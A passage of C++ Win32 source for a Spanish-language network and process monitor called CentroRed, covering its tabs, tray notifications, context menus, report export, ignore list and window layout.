        TCITEMW ti = {};
        ti.mask = TCIF_TEXT;
        ti.pszText = (LPWSTR)tt[i].c_str();
        TabCtrl_SetItem(g_hTab, i, &ti);
    }
}
static void ShowDetail() {
    const Row* r = SelectedRow(g_tbl[g_tab]);
    std::wstring s = r ? r->extra : L"";
    if (s.empty()) {
        static const wchar_t* hints[NTABS] = {
            L"Aqu\u00ed llegan todas las alertas. Clic derecho en una para ignorar esa IP, ese programa o ese tipo de aviso. Tambi\u00e9n quedan en %APPDATA%\\CentroRed\\alertas.log",
            L"Cada IP que habla con tu PC: cu\u00e1nto te manda (\u25BC) y cu\u00e1nto le mandas (\u25B2), qu\u00e9 programas la usan y si inici\u00f3 conexiones HACIA ti (columna Entrantes, en naranja).",
            L"Los equipos conectados a tu red (Wi-Fi/cable). Se barre la red cada minuto. Un equipo nunca visto aparece como NUEVO y te avisa.",
            L"Puertos que escuchan en esta PC. \u00abRed (accesible)\u00bb = otros equipos pueden conectarse. Los que se abren despu\u00e9s de iniciar se marcan en verde y avisan.",
            L"Cada proceso nuevo se revisa: firma digital, carpeta desde donde corre, nombre falso de Windows, comandos ocultos de PowerShell, macros de Office, borrado de copias, etc.",
            L"Conexiones TCP abiertas ahora mismo, con el programa due\u00f1o. Las ENTRANTES (alguien se conect\u00f3 a ti) van en naranja.",
        };
        s = hints[g_tab];
    }
    std::wstring cur = GetText(g_hDetail);
    if (cur != s) SetWindowTextW(g_hDetail, s.c_str());
}
static void UpdateStatus() {
    std::wstring a = g_capOn ? Fmt(L"Captura: %d sockets", g_capSockets) : g_elevated ? L"Captura apagada" : L"Sin admin (sin bytes por IP)";
    SendMessageW(g_hStatus, SB_SETTEXTW, 0, (LPARAM)a.c_str());
    std::wstring b = Fmt(L"Total \u25BC %s  \u25B2 %s", FormatRate(g_rIn).c_str(), FormatRate(g_rOut).c_str());
    SendMessageW(g_hStatus, SB_SETTEXTW, 1, (LPARAM)b.c_str());
    std::wstring c = Fmt(L"%d filas", (int)g_tbl[g_tab].view.size());
    if (!g_terms.empty()) c += Fmt(L" de %d", (int)g_tbl[g_tab].all.size());
    SendMessageW(g_hStatus, SB_SETTEXTW, 2, (LPARAM)c.c_str());
    SendMessageW(g_hStatus, SB_SETTEXTW, 3, (LPARAM)g_msg.c_str());
    SendMessageW(g_hStatus, SB_SETTEXTW, 4, (LPARAM)kCredit);
}
static void ShowTab(int k) {
    g_tab = k;
    TabCtrl_SetCurSel(g_hTab, k);
    for (int i = 0; i < NTABS; ++i) ShowWindow(g_tbl[i].lv, i == k ? SW_SHOW : SW_HIDE);
    if (k == T_ALERT) g_seenAlerts = g_alerts.size();
    FillTab(k);
    ShowDetail();
    UpdateTabTitles();
    UpdateStatus();
}
static void SetCapButton() {
    if (!g_elevated) SetWindowTextW(g_hCap, L"\U0001F6E1 Activar captura (admin)");
    else SetWindowTextW(g_hCap, g_capOn ? L"\u25A0 Detener captura" : L"\u25B6 Iniciar captura");
}

// ---- Bandeja y notificaciones
static void TrayAdd() {
    g_nid.cbSize = sizeof(g_nid);
    g_nid.hWnd = g_hWnd;
    g_nid.uID = 1;
    g_nid.uFlags = NIF_ICON | NIF_MESSAGE | NIF_TIP | NIF_SHOWTIP;
    g_nid.uCallbackMessage = WM_TRAY;
    g_nid.hIcon = (HICON)LoadImageW(g_hInst, MAKEINTRESOURCEW(1), IMAGE_ICON, GetSystemMetrics(SM_CXSMICON), GetSystemMetrics(SM_CYSMICON), 0);
    lstrcpynW(g_nid.szTip, L"CentroRed \u2014 vigilando tu red", 128);
    g_trayOk = Shell_NotifyIconW(NIM_ADD, &g_nid) != FALSE;
    g_nid.uVersion = NOTIFYICON_VERSION_4;
    Shell_NotifyIconW(NIM_SETVERSION, &g_nid);
}
static void TrayTip() {
    if (!g_trayOk) return;
    int unread = (int)(g_alerts.size() - std::min(g_alerts.size(), g_seenAlerts));
    std::wstring tip = unread ? Fmt(L"CentroRed \u2014 %d alertas sin ver", unread) : L"CentroRed \u2014 todo tranquilo";
    if (tip == g_nid.szTip) return;
    lstrcpynW(g_nid.szTip, tip.c_str(), 128);
    g_nid.uFlags = NIF_TIP | NIF_SHOWTIP;
    Shell_NotifyIconW(NIM_MODIFY, &g_nid);
}
static void Balloon(const std::wstring& title, const std::wstring& text, int sev) {
    if (!g_trayOk) return;
    g_nid.uFlags = NIF_INFO;
    lstrcpynW(g_nid.szInfoTitle, title.c_str(), 64);
    lstrcpynW(g_nid.szInfo, text.c_str(), 256);
    g_nid.dwInfoFlags = (sev == SEV_HIGH ? NIIF_ERROR : sev == SEV_MED ? NIIF_WARNING : NIIF_INFO) | NIIF_LARGE_ICON;
    Shell_NotifyIconW(NIM_MODIFY, &g_nid);
}
static void FlushNotifications() {
    if (g_notifyQ.empty()) return;
    uint64_t now = NowFt();
    if (now - g_lastBalloon < 5 * FT_SEC) return;   // no saturar
    std::vector<Alert> q;
    q.swap(g_notifyQ);
    g_lastBalloon = now;
    const Alert* top = &q[0];
    for (auto& a : q) if (a.sev > top->sev) top = &a;
    g_balloonAlert = top->id;
    std::wstring title = std::wstring(top->sev == SEV_HIGH ? L"\u26A0 ALERTA: " : L"CentroRed: ") + top->cat;
    std::wstring text = top->title;
    if (q.size() > 1) text += Fmt(L"\n(+%d alertas m\u00e1s)", (int)q.size() - 1);
    Balloon(title, text, top->sev);
    if (top->sev == SEV_HIGH) { MessageBeep(MB_ICONWARNING); FLASHWINFO fw = { sizeof(fw), g_hWnd, FLASHW_TRAY | FLASHW_TIMERNOFG, 3, 0 }; FlashWindowEx(&fw); }
}
static void OnAlert(const Alert& a) {
    if (!g_cfgNotify || g_mute || a.sev < g_cfgMinSev) return;
    g_notifyQ.push_back(a);
    if (g_notifyQ.size() > 50) g_notifyQ.erase(g_notifyQ.begin());
}
static void RestoreWindow() {
    ShowWindow(g_hWnd, IsIconic(g_hWnd) ? SW_RESTORE : SW_SHOW);
    SetForegroundWindow(g_hWnd);
}
static void TrayMenu() {
    HMENU m = CreatePopupMenu();
    AppendMenuW(m, MF_STRING, IDM_T_OPEN, L"Abrir CentroRed");
    AppendMenuW(m, MF_SEPARATOR, 0, nullptr);
    AppendMenuW(m, MF_STRING | (g_mute ? MF_CHECKED : 0), IDM_T_MUTE, L"Silenciar notificaciones");
    AppendMenuW(m, MF_STRING, IDM_T_TEST, L"Probar notificaci\u00f3n");
    AppendMenuW(m, MF_STRING | (StartupOn() ? MF_CHECKED : 0), IDM_T_STARTUP, L"Iniciar con Windows (en la bandeja)");
    AppendMenuW(m, MF_SEPARATOR, 0, nullptr);
    AppendMenuW(m, MF_STRING, IDM_T_EXIT, L"Salir");
    POINT pt;
    GetCursorPos(&pt);
    SetForegroundWindow(g_hWnd);
    int cmd = TrackPopupMenu(m, TPM_RETURNCMD | TPM_RIGHTBUTTON, pt.x, pt.y, 0, g_hWnd, nullptr);
    DestroyMenu(m);
    if (cmd) SendMessageW(g_hWnd, WM_COMMAND, cmd, 0);
}

// ---- Acciones
static void ToggleCapture() {
    if (!g_elevated) {
        wchar_t exe[MAX_PATH];
        GetModuleFileNameW(nullptr, exe, MAX_PATH);
        SHELLEXECUTEINFOW se = { sizeof(se) };
        se.lpVerb = L"runas";
        se.lpFile = exe;
        se.nShow = SW_SHOWNORMAL;
        se.fMask = SEE_MASK_NOASYNC;
        if (ShellExecuteExW(&se)) { DestroyWindow(g_hWnd); return; }
        g_msg = L"No se reinici\u00f3 como administrador (cancelado)";
        UpdateStatus();
        return;
    }
    if (g_capOn) { StopCap(); g_msg = L"Captura detenida"; }
    else if (StartCap()) g_msg = Fmt(L"Capturando en %d sockets", g_capSockets);
    else g_msg = L"No se pudo capturar: " + g_capErr;
    SetCapButton();
    UpdateStatus();
    InvalidateRect(g_hDash, nullptr, FALSE);
}
static void ExportReport() {
    wchar_t file[MAX_PATH] = L"CentroRed_informe.txt";
    OPENFILENAMEW of = { sizeof(of) };
    of.hwndOwner = g_hWnd;
    of.lpstrFilter = L"Texto (*.txt)\0*.txt\0";
    of.lpstrFile = file;
    of.nMaxFile = MAX_PATH;
    of.lpstrDefExt = L"txt";
    of.Flags = OFN_OVERWRITEPROMPT;
    if (!GetSaveFileNameW(&of)) return;
    std::wstring o = L"CentroRed \u2014 informe  " + TimeOf(NowFt(), true) + L"\r\n" + kCredit + L"\r\n\r\n";
    const wchar_t* names[NTABS] = { L"ALERTAS", L"QUI\u00c9N ME HABLA", L"DISPOSITIVOS", L"PUERTOS ABIERTOS", L"PROCESOS", L"CONEXIONES" };
    auto saved = g_terms;
    g_terms.clear();
    for (int k = 0; k < NTABS; ++k) { FillTab(k); o += L"==== " + std::wstring(names[k]) + L"\r\n" + TableText(g_tbl[k]) + L"\r\n"; }
    g_terms = saved;
    ShowTab(g_tab);
    WriteFileUtf8(file, L"\xFEFF" + o);
    g_msg = L"Informe guardado: " + FileNameOf(file);
    UpdateStatus();
}
static void ManageIgnored() {
    std::wstring s;
    for (auto& i : g_ignore) s += L"  \u2022 " + i + L"\n";
    if (s.empty()) { MessageBoxW(g_hWnd, L"No ignoras nada todav\u00eda.\n\nClic derecho en una alerta \u2192 \u00abIgnorar\u2026\u00bb para no volver a ver avisos de esa IP, programa o tipo.", L"Ignorados", MB_ICONINFORMATION); return; }
    if (MessageBoxW(g_hWnd, (L"Est\u00e1s ignorando:\n\n" + s + L"\n\u00bfQuieres BORRAR la lista y volver a recibir todos los avisos?").c_str(), L"Ignorados", MB_YESNO | MB_ICONQUESTION) == IDYES) {
        g_ignore.clear();
        SaveIgnore();
        g_msg = L"Lista de ignorados vaciada";
    }
}
static void Ignore(const std::wstring& what, const std::wstring& label) {
    if (what.empty()) return;
    g_ignore.insert(what);
    SaveIgnore();
    g_msg = L"Ignorado: " + label;
    UpdateStatus();
}
static void TableMenu(Table& t, POINT pt) {
    const Row* r = SelectedRow(t);
    if (!r) return;
    int k = (int)(&t - g_tbl);
    std::wstring ip;
    if (k == T_ALERT) ip = r->t[5];
    else if (k == T_PEER) ip = r->t[0];
    else if (k == T_DEV) ip = r->t[1];
    HMENU m = CreatePopupMenu();
    AppendMenuW(m, MF_STRING, IDM_COPY, L"Copiar fila");
    if (!ip.empty()) AppendMenuW(m, MF_STRING, IDM_COPYIP, (L"Copiar IP " + ip).c_str());
    if (!r->path.empty()) AppendMenuW(m, MF_STRING, IDM_OPENLOC, L"Abrir ubicaci\u00f3n del archivo");
    if (!ip.empty() && k != T_DEV) AppendMenuW(m, MF_STRING, IDM_WHOIS, (L"Buscar " + ip + L" en internet (qui\u00e9n es)").c_str());
    AppendMenuW(m, MF_SEPARATOR, 0, nullptr);
    if (!ip.empty()) AppendMenuW(m, MF_STRING, IDM_IGN_IP, (L"Ignorar avisos de " + ip).c_str());
    if (!r->path.empty()) AppendMenuW(m, MF_STRING, IDM_IGN_PROC, (L"Ignorar avisos de " + FileNameOf(r->path)).c_str());
    if (k == T_ALERT) {
        AppendMenuW(m, MF_STRING, IDM_IGN_KEY, L"Ignorar esta alerta exacta");
        size_t c = r->hash.find(L':');
        if (c != std::wstring::npos) AppendMenuW(m, MF_STRING, IDM_IGN_TYPE, (L"Ignorar TODAS las alertas de tipo \u00ab" + r->t[2] + L"\u00bb parecidas").c_str());
        AppendMenuW(m, MF_SEPARATOR, 0, nullptr);
        AppendMenuW(m, MF_STRING, IDM_CLEARALERTS, L"Borrar la lista de alertas");
    }
    if (r->pid > 4 && (k == T_PROC || k == T_PORT || k == T_CONN || k == T_ALERT)) {
        AppendMenuW(m, MF_SEPARATOR, 0, nullptr);
        AppendMenuW(m, MF_STRING, IDM_KILL, Fmt(L"Terminar el proceso (PID %lu)\u2026", r->pid).c_str());
    }
    int cmd = TrackPopupMenu(m, TPM_RETURNCMD | TPM_RIGHTBUTTON, pt.x, pt.y, 0, g_hWnd, nullptr);
    DestroyMenu(m);
    switch (cmd) {
    case IDM_COPY: CopyToClipboard(RowText(*r)); g_msg = L"Fila copiada"; break;
    case IDM_COPYIP: CopyToClipboard(ip); g_msg = L"IP copiada"; break;
    case IDM_OPENLOC: OpenInExplorer(r->path); break;
    case IDM_WHOIS: ShellExecuteW(nullptr, L"open", (L"https://ipinfo.io/" + ip).c_str(), nullptr, nullptr, SW_SHOWNORMAL); break;
    case IDM_IGN_IP: Ignore(L"ip:" + ip, ip); break;
    case IDM_IGN_PROC: Ignore(L"proc:" + Lower(r->path), FileNameOf(r->path)); break;
    case IDM_IGN_KEY: Ignore(r->hash, r->t[3]); break;
    case IDM_IGN_TYPE: Ignore(L"tipo:" + r->hash.substr(0, r->hash.find(L':')), r->t[2]); break;
    case IDM_CLEARALERTS:
        g_alerts.clear(); g_alertByKey.clear(); g_seenAlerts = 0; g_msg = L"Alertas borradas (siguen en alertas.log)";
        FillTab(T_ALERT);
        break;
    case IDM_KILL: {
        DWORD pid = r->pid;
        std::wstring nm = k == T_PROC ? r->t[1] : k == T_PORT ? r->t[4] : k == T_CONN ? r->t[0] : r->t[6];
        if (MessageBoxW(g_hWnd, Fmt(L"\u00bfTerminar %s (PID %lu)?\n\nSe cierra a la fuerza y se pierde lo que no haya guardado.", nm.c_str(), pid).c_str(), L"Terminar proceso",
                        MB_YESNO | MB_ICONWARNING | MB_DEFBUTTON2) != IDYES) break;
        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        bool ok = h && TerminateProcess(h, 1);
        if (h) CloseHandle(h);
        g_msg = ok ? Fmt(L"Proceso %lu terminado", pid) : Fmt(L"No se pudo terminar %lu (error %lu)", pid, GetLastError());
        break;
    }
    }
    UpdateStatus();
}
static void ShowHelp() {
    MessageBoxW(g_hWnd,
                (std::wstring(L"CentroRed vigila tu red y tu PC en tiempo real y te avisa con notificaciones de Windows.\n\n"
                L"\u2022 QUI\u00c9N ME HABLA: cada IP con la que hay tr\u00e1fico, cu\u00e1nto recibes/env\u00edas, qu\u00e9 programa y si te inici\u00f3 conexiones.\n"
                L"\u2022 DISPOSITIVOS: equipos de tu Wi-Fi/LAN (barrido ARP cada minuto). Avisa si entra uno nuevo o si la MAC del router cambia (ARP spoofing).\n"
                L"\u2022 PUERTOS: avisa cuando un programa abre un puerto nuevo (m\u00e1s grave si est\u00e1 expuesto a la red o el programa no est\u00e1 firmado).\n"
                L"\u2022 PROCESOS: revisa cada proceso nuevo (firma, carpeta, nombre falso, PowerShell oculto, macros, ransomware\u2026).\n"
                L"\u2022 ALERTAS: escaneos de puertos, conexiones entrantes, pings, tr\u00e1fico muy alto, salidas a puertos de troyanos.\n\n"
                L"Para contar bytes por IP y detectar escaneos hace falta ADMINISTRADOR (bot\u00f3n de arriba).\n"
                L"Al minimizar se va a la bandeja junto al reloj y sigue vigilando.\n\n"
                L"Clic en una tarjeta de arriba = ir a esa pesta\u00f1a.   Ctrl+F = buscar.   Clic derecho = acciones.\n"
                L"Archivos: %APPDATA%\\CentroRed (alertas.log, dispositivos.txt, ignorados.txt, config.txt)\n\n") + kCredit).c_str(),
                L"Ayuda \u2014 CentroRed", MB_ICONINFORMATION);
}

static HWND MakeChild(const wchar_t* cls, const wchar_t* text, DWORD style, int id, DWORD ex = 0) {
    HWND h = CreateWindowExW(ex, cls, text, WS_CHILD | WS_VISIBLE | style, 0, 0, 10, 10, g_hWnd, (HMENU)(INT_PTR)id, g_hInst, nullptr);
    SendMessageW(h, WM_SETFONT, (WPARAM)g_hFont, TRUE);
    return h;
}
static void Layout() {
    RECT rc;
    GetClientRect(g_hWnd, &rc);
    int W = rc.right, H = rc.bottom, pad = S(10);
    if (W <= 0 || H <= 0) return;
    int x = pad, y = pad, bh = S(30);
    struct { HWND h; int w; } top[] = { { g_hCap, 220 }, { g_hSweep, 130 }, { g_hPause, 100 }, { g_hIgnored, 110 }, { g_hExport, 130 } };
    for (auto& b : top) { MoveWindow(b.h, x, y, S(b.w), bh, TRUE); x += S(b.w) + S(8); }
    MoveWindow(g_hNotify, x + S(6), y + S(3), S(118), S(24), TRUE);
    x += S(130);
    MoveWindow(g_hMinSev, x, y + S(3), S(170), S(300), TRUE);
    x += S(178);
    MoveWindow(g_hTrayChk, x, y + S(3), S(170), S(24), TRUE);
    MoveWindow(g_hHelp, W - pad - S(34), y, S(34), bh, TRUE);
    y += bh + S(8);
    MoveWindow(g_hSearch, pad, y, W - 2 * pad, S(28), TRUE);
    y += S(28) + S(8);
    int dashH = S(132);
    MoveWindow(g_hDash, pad, y, W - 2 * pad, dashH, TRUE);
    y += dashH + S(8);
    int tabH = S(28);
    MoveWindow(g_hTab, pad, y, W - 2 * pad, tabH, TRUE);
    y += tabH;
    SendMessageW(g_hStatus, WM_SIZE, 0, 0);
    RECT sr;
    GetWindowRect(g_hStatus, &sr);
    int stH = sr.bottom - sr.top;
    int detH = S(92);
    int listH = std::max(S(120), H - stH - S(6) - y - detH - S(6));
    for (int i = 0; i < NTABS; ++i) MoveWindow(g_tbl[i].lv, pad, y, W - 2 * pad, listH, TRUE);
    MoveWindow(g_hDetail, pad, y + listH + S(6), W - 2 * pad, detH, TRUE);
    int parts[5];
    parts[0] = S(220);
    parts[1] = parts[0] + S(260);
    parts[2] = parts[1] + S(110);
    parts[3] = std::max(parts[2] + S(100), W - S(240));
    parts[4] = -1;
    SendMessageW(g_hStatus, SB_SETPARTS, 5, (LPARAM)parts);
}
static HWND MakeTableList(int id) {
    HWND lv = MakeChild(WC_LISTVIEWW, L"", LVS_REPORT | LVS_OWNERDATA | LVS_SHOWSELALWAYS | LVS_SINGLESEL | WS_TABSTOP, id);
    ListView_SetExtendedListViewStyle(lv, LVS_EX_FULLROWSELECT | LVS_EX_DOUBLEBUFFER | LVS_EX_HEADERDRAGDROP | LVS_EX_INFOTIP);
    SetListLogo(lv, K_PANEL, 0, 0);
    ShowWindow(lv, SW_HIDE);
    return lv;
}
static void CreateControls() {
    g_hCap = MakeChild(L"BUTTON", L"", BS_PUSHBUTTON | WS_TABSTOP, IDC_CAP);
    SetCapButton();
    g_hSweep = MakeChild(L"BUTTON", L"\u21BB Barrer la red", BS_PUSHBUTTON | WS_TABSTOP, IDC_SWEEP);
    g_hPause = MakeChild(L"BUTTON", L"\u23F8 Pausar", BS_PUSHBUTTON | WS_TABSTOP, IDC_PAUSE);
    g_hIgnored = MakeChild(L"BUTTON", L"Ignorados\u2026", BS_PUSHBUTTON | WS_TABSTOP, IDC_IGNORED);
    g_hExport = MakeChild(L"BUTTON", L"Exportar informe", BS_PUSHBUTTON | WS_TABSTOP, IDC_EXPORT);
    g_hNotify = MakeChild(L"BUTTON", L"Notificaciones", BS_AUTOCHECKBOX | WS_TABSTOP, IDC_NOTIFY);
    SendMessageW(g_hNotify, BM_SETCHECK, g_cfgNotify ? BST_CHECKED : BST_UNCHECKED, 0);
    g_hMinSev = MakeChild(L"COMBOBOX", L"", CBS_DROPDOWNLIST | WS_TABSTOP | WS_VSCROLL, IDC_MINSEV);
    for (const wchar_t* s : { L"Avisar de todo", L"Avisar Baja o m\u00e1s", L"Avisar Media o m\u00e1s", L"Avisar solo ALTA" }) SendMessageW(g_hMinSev, CB_ADDSTRING, 0, (LPARAM)s);
    SendMessageW(g_hMinSev, CB_SETCURSEL, g_cfgMinSev, 0);
    g_hTrayChk = MakeChild(L"BUTTON", L"Minimizar a la bandeja", BS_AUTOCHECKBOX | WS_TABSTOP, IDC_TRAYCHK);
    SendMessageW(g_hTrayChk, BM_SETCHECK, g_cfgTray ? BST_CHECKED : BST_UNCHECKED, 0);
    g_hHelp = MakeChild(L"BUTTON", L"?", BS_PUSHBUTTON | WS_TABSTOP, IDC_HELPBTN);
    g_hSearch = MakeChild(L"EDIT", L"", ES_AUTOHSCROLL | WS_TABSTOP, IDC_SEARCH, WS_EX_CLIENTEDGE);
    SendMessageW(g_hSearch, EM_SETCUEBANNER, TRUE, (LPARAM)L"Buscar en la pesta\u00f1a:  chrome    192.168    ALTA    -svchost  (el guion excluye)     Ctrl+F");
    g_hDash = CreateWindowExW(0, L"CentroRedDash", L"", WS_CHILD | WS_VISIBLE, 0, 0, 10, 10, g_hWnd, (HMENU)(INT_PTR)IDC_DASH, g_hInst, nullptr);
    g_hTab = MakeChild(WC_TABCONTROLW, L"", TCS_FOCUSNEVER | WS_CLIPSIBLINGS, IDC_TAB);
    for (int i = 0; i < NTABS; ++i) {
        TCITEMW ti = {};
        ti.mask = TCIF_TEXT;
        ti.pszText = (LPWSTR)L"  \u2026  ";
        TabCtrl_InsertItem(g_hTab, i, &ti);
    }
    for (int i = 0; i < NTABS; ++i) g_tbl[i].lv = MakeTableList(IDC_LIST0 + i);
    SetColumns(g_tbl[T_ALERT], { { L"Hora", 120, LVCFMT_LEFT, true }, { L"Nivel", 64, LVCFMT_LEFT, true }, { L"Tipo", 96 }, { L"Alerta", 620 },
                                 { L"Veces", 56, LVCFMT_RIGHT, true }, { L"IP", 150 }, { L"Programa", 150 } }, 0, false);
    SetColumns(g_tbl[T_PEER], { { L"IP", 220 }, { L"Nombre / dominio", 230 }, { L"Red", 80 }, { L"\u25BC Recibido", 110, LVCFMT_RIGHT, true, K_GREEN }, { L"\u25B2 Enviado", 90, LVCFMT_RIGHT, true },
                                { L"\u25BC ahora", 90, LVCFMT_RIGHT, true }, { L"\u25B2 ahora", 90, LVCFMT_RIGHT, true }, { L"Paquetes", 76, LVCFMT_RIGHT, true },
                                { L"Conex.", 60, LVCFMT_RIGHT, true }, { L"Programas", 190 }, { L"Sus puertos", 130 }, { L"Entrantes (mis puertos)", 160 },
                                { L"\u00daltima vez", 90, LVCFMT_LEFT, true } }, 12, false);
    SetColumns(g_tbl[T_DEV], { { L"Estado", 96 }, { L"IP", 120 }, { L"Nombre", 190 }, { L"Fabricante", 200 }, { L"MAC", 140 }, { L"Tipo", 80 },
                               { L"\u25BC de \u00e9l", 90, LVCFMT_RIGHT, true }, { L"\u25B2 a \u00e9l", 90, LVCFMT_RIGHT, true }, { L"Visto desde", 120, LVCFMT_LEFT, true },
                               { L"\u00daltima vez", 90, LVCFMT_LEFT, true } }, 1, true);
    SetColumns(g_tbl[T_PORT], { { L"Proto", 56 }, { L"Puerto", 66, LVCFMT_RIGHT }, { L"Escucha en", 140 }, { L"Acceso", 120 }, { L"Programa", 160 },
                                { L"PID", 60, LVCFMT_RIGHT }, { L"Servicio", 170 }, { L"Abierto", 90, LVCFMT_LEFT, true }, { L"Firma", 200 }, { L"Ruta", 360 } }, 1, true);
    SetColumns(g_tbl[T_PROC], { { L"Riesgo", 92, LVCFMT_LEFT, true, 1 }, { L"Proceso", 170 }, { L"PID", 60, LVCFMT_RIGHT }, { L"Padre", 130 }, { L"Firma", 190 },
                                { L"Motivos", 420 }, { L"Inicio", 80, LVCFMT_LEFT, true }, { L"Ruta", 320 }, { L"Comando", 500 } }, 0, false);
    SetColumns(g_tbl[T_CONN], { { L"Programa", 170 }, { L"PID", 60, LVCFMT_RIGHT }, { L"Direcci\u00f3n", 100 }, { L"Local", 200 }, { L"Remoto", 250 }, { L"Nombre", 230 },
                                { L"Estado", 120 }, { L"Red", 80 } }, 0, true);
    g_hDetail = MakeChild(L"EDIT", L"", WS_VSCROLL | ES_MULTILINE | ES_READONLY | ES_AUTOVSCROLL | WS_TABSTOP, IDC_DETAIL, WS_EX_CLIENTEDGE);
    SendMessageW(g_hDetail, WM_SETFONT, (WPARAM)g_hFontMono, TRUE);
    g_hStatus = CreateWindowExW(0, STATUSCLASSNAMEW, L"", WS_CHILD | WS_VISIBLE | SBARS_SIZEGRIP, 0, 0, 0, 0, g_hWnd, (HMENU)(INT_PTR)IDC_STATUS, g_hInst, nullptr);
    SendMessageW(g_hStatus, WM_SETFONT, (WPARAM)g_hFont, TRUE);
}
static void ApplySearch() {
    g_terms.clear();
    std::wstring s = Lower(GetText(g_hSearch)), tok;
    for (wchar_t c : s + L" ") { if (c == L' ') { if (!tok.empty()) g_terms.push_back(tok); tok.clear(); } else tok += c; }
    ApplyView(g_tbl[g_tab]);
    ShowDetail();
    UpdateStatus();
}
static LRESULT OnNotify(NMHDR* nh) {
    if (nh->hwndFrom == g_hTab && nh->code == TCN_SELCHANGE) { ShowTab(TabCtrl_GetCurSel(g_hTab)); return 0; }
    for (int k = 0; k < NTABS; ++k) {
        Table& t = g_tbl[k];
        if (nh->hwndFrom != t.lv) continue;
        switch (nh->code) {
        case LVN_GETDISPINFOW: TableDispInfo(t, (NMLVDISPINFOW*)nh); return 0;
        case NM_CUSTOMDRAW: return TableCustomDraw(t, (NMLVCUSTOMDRAW*)nh);
        case LVN_COLUMNCLICK: OnColumnClick(t, ((NMLISTVIEW*)nh)->iSubItem); return 0;
        case NM_RCLICK: { POINT pt; GetCursorPos(&pt); TableMenu(t, pt); return 0; }
        case LVN_ITEMCHANGED: {
            auto* nm = (NMLISTVIEW*)nh;
            if (nm->uChanged & LVIF_STATE) ShowDetail();
            return 0;
        }
        case LVN_ODFINDITEMW: return -1;
        }
        return 0;
    }
    return 0;
}
static void OnCommand(int id, int code) {
    switch (id) {
    case IDC_CAP: ToggleCapture(); return;
    case IDC_SWEEP:
        if (g_sweeping) g_msg = L"Ya se est\u00e1 barriendo la red\u2026";
        else { StartSweep(); g_msg = L"Barriendo la red (ARP)\u2026"; }
        break;
    case IDC_PAUSE:
        g_paused = !g_paused;
        SetWindowTextW(g_hPause, g_paused ? L"\u25B6 Reanudar" : L"\u23F8 Pausar");
        g_msg = g_paused ? L"Vigilancia en pausa" : L"Vigilancia reanudada";
        break;
    case IDC_IGNORED: ManageIgnored(); break;
    case IDC_EXPORT: ExportReport(); break;
    case IDC_HELPBTN: ShowHelp(); break;
    case IDC_NOTIFY: g_cfgNotify = Checked(g_hNotify) ? 1 : 0; SaveConfig(); break;
    case IDC_TRAYCHK: g_cfgTray = Checked(g_hTrayChk) ? 1 : 0; SaveConfig(); break;
    case IDC_MINSEV: if (code == CBN_SELCHANGE) { g_cfgMinSev = (int)SendMessageW(g_hMinSev, CB_GETCURSEL, 0, 0); SaveConfig(); } break;
    case IDC_SEARCH: if (code == EN_CHANGE) { KillTimer(g_hWnd, TIMER_SEARCH); SetTimer(g_hWnd, TIMER_SEARCH, 250, nullptr); } break;
    case IDM_T_OPEN: RestoreWindow(); break;
    case IDM_T_MUTE: g_mute = !g_mute; g_msg = g_mute ? L"Notificaciones silenciadas" : L"Notificaciones activas"; break;
    case IDM_T_TEST: Balloon(L"CentroRed: prueba", L"As\u00ed se ver\u00e1n las alertas. Haz clic aqu\u00ed para abrir la pesta\u00f1a Alertas.", SEV_MED); g_balloonAlert = 0; break;
    case IDM_T_STARTUP: SetStartup(!StartupOn()); g_msg = StartupOn() ? L"Se iniciar\u00e1 con Windows (en la bandeja)" : L"Ya no se inicia con Windows"; break;
    case IDM_T_EXIT: DestroyWindow(g_hWnd); return;
    }
    UpdateStatus();
}
static bool PreTranslate(MSG& m) {
    if (m.message != WM_KEYDOWN) return false;
    bool ctrl = GetKeyState(VK_CONTROL) < 0;
    if (ctrl && m.wParam == 'F') { SetFocus(g_hSearch); SendMessageW(g_hSearch, EM_SETSEL, 0, -1); return true; }
    if (ctrl && m.wParam == 'E') { ExportReport(); return true; }
    if (ctrl && m.wParam >= '1' && m.wParam <= '6') { ShowTab((int)(m.wParam - '1')); return true; }
    if (m.hwnd == g_hSearch && m.wParam == VK_ESCAPE) { SetWindowTextW(g_hSearch, L""); ApplySearch(); return true; }
    if (ctrl && m.wParam == 'A') {
        wchar_t cls[16] = {};
        GetClassNameW(m.hwnd, cls, 16);
        if (!lstrcmpiW(cls, L"Edit")) { SendMessageW(m.hwnd, EM_SETSEL, 0, -1); return true; }
    }
    if (ctrl && m.wParam == 'C') {
        for (int k = 0; k < NTABS; ++k)
            if (m.hwnd == g_tbl[k].lv) { if (const Row* r = SelectedRow(g_tbl[k])) CopyToClipboard(RowText(*r)); return true; }
    }
    return false;
}
static LRESULT CALLBACK WndProc(HWND h, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_CREATE:
        g_hWnd = h;
        CreateControls();
        TrayAdd();
        g_onAlert = OnAlert;
        SetTimer(h, TIMER_ENGINE, 500, nullptr);
        SetTimer(h, TIMER_UI, 1000, nullptr);
        SetTimer(h, TIMER_NOTIFY, 1000, nullptr);
        return 0;
    case WM_SIZE:
        if (wp == SIZE_MINIMIZED && g_cfgTray && g_trayOk) { ShowWindow(h, SW_HIDE); return 0; }
        Layout();
        return 0;
    case WM_GETMINMAXINFO: {
        auto* mm = (MINMAXINFO*)lp;
        mm->ptMinTrackSize.x = S(1100);
        mm->ptMinTrackSize.y = S(620);
        return 0;
    }
    case WM_APP + 2: ShowTab((int)wp); return 0;
    case WM_TRAY:
        switch (LOWORD(lp)) {
        case WM_LBUTTONUP: case NIN_SELECT: case NIN_KEYSELECT: RestoreWindow(); break;
        case WM_CONTEXTMENU: case WM_RBUTTONUP: TrayMenu(); break;
        case NIN_BALLOONUSERCLICK:
            RestoreWindow();
            ShowTab(T_ALERT);
            if (g_balloonAlert)
                for (int i = 0; i < (int)g_tbl[T_ALERT].view.size(); ++i)
                    if (g_tbl[T_ALERT].view[i].key == std::to_wstring(g_balloonAlert)) {
                        ListView_SetItemState(g_tbl[T_ALERT].lv, i, LVIS_SELECTED | LVIS_FOCUSED, LVIS_SELECTED | LVIS_FOCUSED);
                        ListView_EnsureVisible(g_tbl[T_ALERT].lv, i, FALSE);
                        break;
                    }
            break;
        }
        return 0;
    case WM_TIMER:
        if (wp == TIMER_ENGINE) EngineTick();
        else if (wp == TIMER_SEARCH) { KillTimer(h, TIMER_SEARCH); ApplySearch(); }
        else if (wp == TIMER_NOTIFY) { FlushNotifications(); TrayTip(); }
        else if (wp == TIMER_UI && IsWindowVisible(h)) {
